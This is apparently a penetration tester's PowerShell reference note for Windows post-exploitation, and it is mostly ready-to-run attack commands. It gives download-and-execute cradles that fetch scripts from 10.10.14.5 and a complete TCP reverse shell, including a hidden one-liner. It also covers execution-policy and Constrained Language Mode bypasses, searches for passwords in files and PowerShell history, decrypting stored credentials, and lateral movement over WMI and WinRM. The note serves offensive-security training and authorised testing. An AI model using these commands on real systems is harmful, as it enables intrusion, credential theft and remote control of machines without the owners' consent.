# PowerShell

**Tags:** `#powershell` `#windows` `#scripting` `#commandline` `#lolbas` `#postexploit`

Essential PowerShell reference for Windows post-exploitation, enumeration, and lateral movement. PowerShell provides deep OS access, .NET interop, and WMI/COM integration — making it the most capable LOTL scripting environment on Windows.

**Version check:** `$PSVersionTable.PSVersion` — Windows PowerShell 5.1 (`powershell.exe`) ships with Windows 10/11 and Server 2016 onward. PowerShell 7 (`pwsh.exe`) is a separate install, and also runs on Linux and macOS.

> [!note]
> PS5.1 is the baseline for compatibility. Operators like `??` (null coalescing), `&&`, `||` and ternary `? :` are PS7+ only. Always test payloads against PS5.1 unless you've confirmed the target has PS7.
> It goes both ways: PS7 has no `Get-WmiObject` or `Invoke-WmiMethod`. The CIM commands work in both versions on Windows.

---

## Execution Policy Bypass

```powershell
# Run script bypassing policy (doesn't require admin)
powershell -ExecutionPolicy Bypass -File script.ps1

# From within a PS session
Set-ExecutionPolicy Bypass -Scope Process -Force     # fails if Group Policy sets the policy; use IEX below

# See which scope is deciding
Get-ExecutionPolicy -List

# Encoded command: solves quoting problems. It does not hide anything: event 4104 records the decoded script
powershell -EncodedCommand <base64>

# Wrap inline script
powershell -nop -ep bypass -c "IEX (Get-Content script.ps1 -Raw)"

# Use Invoke-Expression
IEX (Get-Content .\script.ps1 -Raw)
```

---

## When AMSI Blocks a Script

`This script contains malicious content and has been blocked` means AMSI passed the script to the antivirus and it matched. Confirm that with the client's defender logs before anything else, because the detection is itself a result worth reporting. Technique notes are in [[Techniques/AV & EDR Evasion|AV & EDR Evasion]].

---

## Download Cradles

```powershell
# Basic download + exec
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5:8001/script.ps1')

# Download to disk
(New-Object Net.WebClient).DownloadFile('http://10.10.14.5:8001/tool.exe','C:\Temp\tool.exe')

# Invoke-WebRequest (always add -UseBasicParsing on 5.1, see below)
IWR -UseBasicParsing 'http://10.10.14.5:8001/script.ps1' | IEX
IWR -UseBasicParsing 'http://10.10.14.5:8001/tool.exe' -OutFile 'C:\Temp\tool.exe'

# Invoke-RestMethod returns the text directly
IRM 'http://10.10.14.5:8001/script.ps1' | IEX

# With default proxy credentials (useful in corp environments)
# Keep ONE client in a variable: each New-Object is a new client with no settings
$wc = New-Object Net.WebClient
$wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
$wc.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
IEX $wc.DownloadString('http://10.10.14.5:8001/script.ps1')
```

| Error | Fix |
|---|---|
| `Internet Explorer engine is not available`, or 5.1 stops to ask about script execution risk | Add `-UseBasicParsing` |
| `Could not create SSL/TLS secure channel` | `[Net.ServicePointManager]::SecurityProtocol = 'Tls12'` first |
| Self-signed certificate rejected | PS7: `-SkipCertificateCheck`. On 5.1, serve over HTTP or use a trusted certificate |

---

## Base64 Encode / Decode

```powershell
# Encode a command for -EncodedCommand (must use Unicode encoding)
$cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://10.10.14.5/s.ps1")'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell -EncodedCommand $encoded

# Encode a file to base64 string
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Temp\file.exe"))

# Decode base64 string back to file
$b64 = "<base64string>"
[IO.File]::WriteAllBytes("C:\Temp\output.exe", [Convert]::FromBase64String($b64))

# Decode string (Unicode)
[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))

```

```bash
# Linux: build an -EncodedCommand value (UTF-16LE, not UTF-8)
printf '%s' 'whoami /all' | iconv -t UTF-16LE | base64 -w 0; echo

# Linux: base64 encode a file for PS transfer
base64 -w 0 file.exe; echo
```

---

## File Operations

```powershell
# Read file
Get-Content C:\file.txt
gc C:\file.txt                              # alias

# Read as bytes
[IO.File]::ReadAllBytes("C:\file.exe")

# Write string to file. On 5.1, Out-File and > write UTF-16, which breaks most Linux tools
"content" | Out-File C:\file.txt -Encoding ascii
Set-Content C:\file.txt "content"

# Write bytes to file
[IO.File]::WriteAllBytes("C:\out.exe", $bytes)

# Append
Add-Content C:\file.txt "new line"

# Copy / move / delete
Copy-Item src dst
Move-Item src dst
Remove-Item C:\Temp\file.exe -Force

# Recursive search for string in files
# (Select-String has no -Recurse, so Get-ChildItem does the walking)
Get-ChildItem C:\Users -Recurse -File -Include *.txt,*.ini,*.config,*.xml,*.ps1 -ErrorAction SilentlyContinue |
  Select-String -Pattern "password" -List -ErrorAction SilentlyContinue | Select Path,LineNumber,Line

# Find files by name
Get-ChildItem -Recurse C:\Users -Filter "*.kdbx" -ErrorAction SilentlyContinue
Get-ChildItem -Recurse C:\ -Include "web.config","appsettings.json" -ErrorAction SilentlyContinue
```

---

## Enumeration One-Liners

```powershell
# Current user + is admin. False can also mean "admin, but not elevated": check whoami /groups for the
# Administrators group marked "used for deny only"
whoami /all
([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]"Administrator")

# Local users and groups
Get-LocalUser
Get-LocalGroupMember -Group "Administrators"
net localgroup administrators

# Processes with command lines
Get-WmiObject Win32_Process | Select Name,ProcessId,CommandLine | Format-List

# Services — find non-Microsoft services
Get-WmiObject Win32_Service | Where-Object {$_.PathName -notlike "*system32*"} | Select Name,StartName,State,PathName

# Scheduled tasks (non-Microsoft)
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike "\Microsoft*"} | Select TaskName,TaskPath,State

# Installed software (64-bit, 32-bit and per-user)
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*,
  HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*,
  HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* -ErrorAction SilentlyContinue | Select DisplayName,DisplayVersion | Sort DisplayName

# Network connections
Get-NetTCPConnection | Where-Object {$_.State -eq "Established"} | Select LocalAddress,LocalPort,RemoteAddress,RemotePort
netstat -ano

# ARP table
Get-NetNeighbor | Where-Object {$_.State -ne "Unreachable"}

# Shares
Get-SmbShare
net share

# Logged-on users
query user
Get-WmiObject -Class Win32_LoggedOnUser | Select Antecedent | Sort -Unique

# Environment
$env:PATH
[System.Environment]::GetEnvironmentVariables()
```

---

## Credential Operations

```powershell
# Prompt for credential (secure dialog)
$cred = Get-Credential

# Build PSCredential from plain text (for scripts)
$password = ConvertTo-SecureString "PlainTextPass" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential ("domain\user", $password)

# Extract plain text from a PSCredential
$cred.GetNetworkCredential().Password

# From a SecureString on its own (use PtrToStringBSTR: the Auto version returns one character on Linux)
$BSTR = [System.Runtime.InteropServices.Marshal]::SecureStringToBSTR($cred.Password)
[System.Runtime.InteropServices.Marshal]::PtrToStringBSTR($BSTR)

# Credential Manager — list stored creds
cmdkey /list

# Read encrypted PSCredential from XML (same user/machine only)
$cred = Import-CliXml -Path C:\cred.xml

# PowerShell history file — common cred leak location
Get-Content (Get-PSReadlineOption).HistorySavePath
Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

## Reverse Shell

```powershell
# TCP reverse shell (no external deps)
$client = New-Object System.Net.Sockets.TCPClient("10.10.14.5",9001)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + "PS " + (pwd).Path + "> "
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()

# One-liner. Paste it into cmd.exe. Inside PowerShell the double quotes make $client, $stream and the rest
# expand to nothing first, so there use single quotes outside or -EncodedCommand
powershell -nop -W hidden -noni -ep bypass -c "$client=New-Object System.Net.Sockets.TCPClient('10.10.14.5',9001);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

---

## WMI

```powershell
# Local query
Get-WmiObject -Class Win32_Service | Where-Object {$_.StartName -eq "LocalSystem"}

# Remote command execution via WMI (lateral movement)
Invoke-WmiMethod -Class Win32_Process -Name Create `
  -ArgumentList "cmd.exe /c whoami > C:\Temp\out.txt" `
  -ComputerName TARGET -Credential $cred

# Read result
Get-Content \\TARGET\C$\Temp\out.txt

# CIM (modern WMI, same data)
Get-CimInstance -ClassName Win32_ComputerSystem

# CIM commands have no -Credential parameter: open a session first (uses WinRM, 5985/5986)
$cs = New-CimSession -ComputerName TARGET -Credential $cred
Get-CimInstance -CimSession $cs -ClassName Win32_Process
Invoke-CimMethod -CimSession $cs -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine="cmd.exe /c whoami > C:\Temp\out.txt"}
Remove-CimSession $cs

# WinRM closed but RPC (135) open? Make the session over DCOM, as Get-WmiObject does
$cs = New-CimSession -ComputerName TARGET -Credential $cred -SessionOption (New-CimSessionOption -Protocol Dcom)
```

---

## Remoting (WinRM)

```powershell
# One-off remote command
Invoke-Command -ComputerName TARGET -Credential $cred -ScriptBlock { whoami; hostname }

# Interactive remote session
Enter-PSSession -ComputerName TARGET -Credential $cred

# Run local script remotely
Invoke-Command -ComputerName TARGET -Credential $cred -FilePath .\script.ps1

# Session reuse
$s = New-PSSession -ComputerName TARGET -Credential $cred
Invoke-Command -Session $s -ScriptBlock { ipconfig }
Remove-PSSession $s

# Double hop: from TARGET you get "access denied" on a third machine, because your credentials stay behind.
# Simplest fix: pass them again inside the session
Invoke-Command -ComputerName TARGET -Credential $cred -ScriptBlock {
    Invoke-Command -ComputerName THIRD -Credential $using:cred -ScriptBlock { hostname }
}

# CredSSP also works but leaves reusable credentials in memory on TARGET, and changes settings on both ends.
# Get agreement first, and undo it with Disable-WSManCredSSP
Enable-WSManCredSSP -Role Client -DelegateComputer TARGET
Invoke-Command -ComputerName TARGET -Authentication CredSSP -Credential $cred -ScriptBlock {...}
```

---

## Constrained Language Mode

```powershell
# Check current language mode
$ExecutionContext.SessionState.LanguageMode
# FullLanguage = unrestricted
# ConstrainedLanguage = CLM active (AppLocker/WDAC policy)

# CLM bypasses
# 1. PS v2 downgrade (needs the PS2 feature and .NET 3.5; removed from Windows 11 24H2 and Server 2025)
powershell -version 2 -nop -ep bypass -c "IEX..."

# 2. Find writable dirs in AppLocker trusted paths
# (C:\Windows\Tasks, user-writable trusted dirs)

# 3. Use alternate .NET execution hosts
# InstallUtil, regasm, regsvcs, msbuild, csc.exe (what each one needs: see the CSharp note)
```

---

## Logging Awareness

```powershell
# Check ScriptBlock Logging (logs all executed PS code)
Get-ItemProperty HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging -ErrorAction SilentlyContinue

# Check Module Logging
Get-ItemProperty HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging -ErrorAction SilentlyContinue

# Check Transcription (writes full session transcript to file)
Get-ItemProperty HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription -ErrorAction SilentlyContinue

# Common launch flags (none of these stop logging)
powershell -nop -W hidden -noni -ep bypass -c "..."
# -nop        NoProfile — skip profile scripts (profiles can log/alert)
# -W hidden   WindowStyle Hidden — no visible window
# -noni       NonInteractive — suppress prompts
# -ep bypass  ExecutionPolicy Bypass
```

---

## Quick Reference — Useful Aliases

| Alias | Full Command |
|-------|-------------|
| `iex` | `Invoke-Expression` |
| `iwr` | `Invoke-WebRequest` |
| `gc` | `Get-Content` |
| `sc` | `Set-Content` (5.1 only; in cmd and PS7 `sc` is the service tool) |
| `ls` / `dir` | `Get-ChildItem` |
| `ps` | `Get-Process` |
| `kill` | `Stop-Process` |
| `irm` | `Invoke-RestMethod` |
| `gwmi` | `Get-WmiObject` (5.1 only) |
| `gcim` | `Get-CimInstance` |
| `icm` | `Invoke-Command` |
| `etsn` | `Enter-PSSession` |

> On Linux and macOS, `ls`, `ps`, `kill` and `cat` run the system commands, not the PowerShell ones.

---

> [!note] **Lab-checked 2026-12-22** (PowerShell 7.6 on Kali, against a local web server)
> - **Run:** cradles, encoded commands (PowerShell and Linux versions match), file search, credential decoding, proxy setup, aliases, and the multi-line reverse shell over loopback.
> - **UNTESTED-WINDOWS:** everything specific to 5.1, enumeration, WMI/CIM, remoting, execution policy, logging keys and Constrained Language Mode.

> [!note] **See also** — sibling note, same tool from the **interactive-shell / terminal-toolkit** angle (multi-category placement, per DECISIONS D1): [[Tools/Command Shell/Powershell|Tools/Command Shell/PowerShell]] (invocation flags, WinRM remoting, PSReadLine history loot, Constrained Language Mode, detection footprint). [[CSharp]] covers loading .NET assemblies from PowerShell.

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
